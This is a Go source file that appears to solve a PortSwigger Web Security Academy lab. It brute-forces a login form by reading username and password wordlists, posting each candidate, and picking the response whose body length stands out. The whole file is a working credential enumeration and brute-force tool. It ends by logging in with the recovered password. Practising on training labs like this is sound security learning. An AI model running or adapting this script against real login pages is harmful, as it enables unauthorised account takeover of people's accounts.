package main

import (
  "bytes"
  "fmt"
  "io"
  "log"
  "mime/multipart"
  "net/http"
  "net/http/cookiejar"
  "os"
  "strings"
  "time"
)

var url = "https://0a210078034de8ca8039f8e0003a00b3.web-security-academy.net/login"


func writeFields(writer *multipart.Writer, textFields map[string]string) {
    for key, val := range textFields {
      if err := writer.WriteField(key, val); err != nil {
        log.Fatalf("add field: %q: %v", key, err)
      }
    }
    if err := writer.Close(); err != nil {
      log.Fatalf("close writer: %v", err)
    }
}

func createClient() *http.Client {
  jar, err := cookiejar.New(nil)
  if err != nil {
    log.Fatalf("create cookie jar: %v", err)
  }

  client := &http.Client{
    Timeout: 10 * time.Second,
    Jar: jar,
  }
  return client
}

func readLines(filePath string) []string {
  data, err := os.ReadFile(filePath)
  if err != nil {
    log.Fatalf("read file: %s, %v", filePath, err) 
  }

  lines := strings.Split(strings.TrimRight(string(data), "\n"), "\n")
  return lines
}

func sendRequest(client *http.Client, url string, body *bytes.Buffer, contentType string) (*http.Response, []byte) {
    req, err := http.NewRequest(http.MethodPost, url, body)
    if err != nil {
      log.Fatalf("create request: %v", err)
    }
    req.Header.Set("Content-Type", contentType)

    resp, err := client.Do(req)
    if err != nil {
      log.Fatalf("send request: %v", err)
    }

    content, err := io.ReadAll(resp.Body)
    resp.Body.Close()
    if err != nil {
      log.Fatalf("read response body: %v", err)
    }

    return resp, content
}
type EnumDefault struct {
  Username string
  Password string
}

func enum(filePath string, enumDefault *EnumDefault, enumType string) (*string) {
  client := createClient()
  // retrieve session cookie
  resp, err := client.Get(url)
  if err != nil {
    fmt.Printf("get url: %v", err)
  }
  // When use Go’s http.Client, it keeps the underlying TCP connections alive so later requests to the same host can reuse them. That way the client avoids paying the setup cost (DNS, TCP handshake, TLS negotiation) for every request. For reuse to work, each response body has to be read to completion (or explicitly closed) so the connection goes back into the pool. If you bail out without closing/draining the body, that connection is stuck in limbo and can’t be reused.
  io.Copy(io.Discard, resp.Body)
  resp.Body.Close()

  textFields := map[string]string {
    "username": "user",
    "password": "pass",
  }

  if enumDefault.Username != "" {
    textFields["username"] = enumDefault.Username
  } 
  if enumDefault.Password != "" {
    textFields["password"] = enumDefault.Password
  }

  lines := readLines(filePath)

  bodyLenGroups := make(map[int][]string)

  for _, line := range lines {
    textFields[enumType] = line

    body := &bytes.Buffer{}
    writer := multipart.NewWriter(body)

    writeFields(writer, textFields)

    resp, content := sendRequest(client, url, body, writer.FormDataContentType())

    fmt.Printf("[%d] %s -> %d\n", resp.StatusCode, line, len(content))

    bodyLenGroups[len(content)] = append(bodyLenGroups[len(content)], line) 
  }

  var least struct {
     length int
     members []string
  }

  for _, val := range bodyLenGroups {

    if least.members == nil || len(val) < least.length {
      least.members = val
      least.length = len(val)
    } else if len(val) == least.length {
      fmt.Printf("manual decision required: %v <-> %v\n", least.members, val)
    }
  }

  if least.length == 1 {
    return &least.members[0]
  }

  log.Fatalf("No candidate found: %v,\n %v", least, bodyLenGroups)

  return nil
}

func main() {
  // username := enum("usernames.txt", "username")
  usernameVal := "au"
  username := &usernameVal
  password := enum("passwords.txt", &EnumDefault{Username: usernameVal, Password: "pass"}, "password")

  if username != nil && password != nil {
    client := createClient()
    body := &bytes.Buffer{}
    writer := multipart.NewWriter(body)

    writeFields(writer, map[string]string{"username": *username, "password": *password})

    resp, content := sendRequest(client, url, body, writer.FormDataContentType())
    fmt.Printf("[%d] %v", resp.StatusCode, content)
  }


}
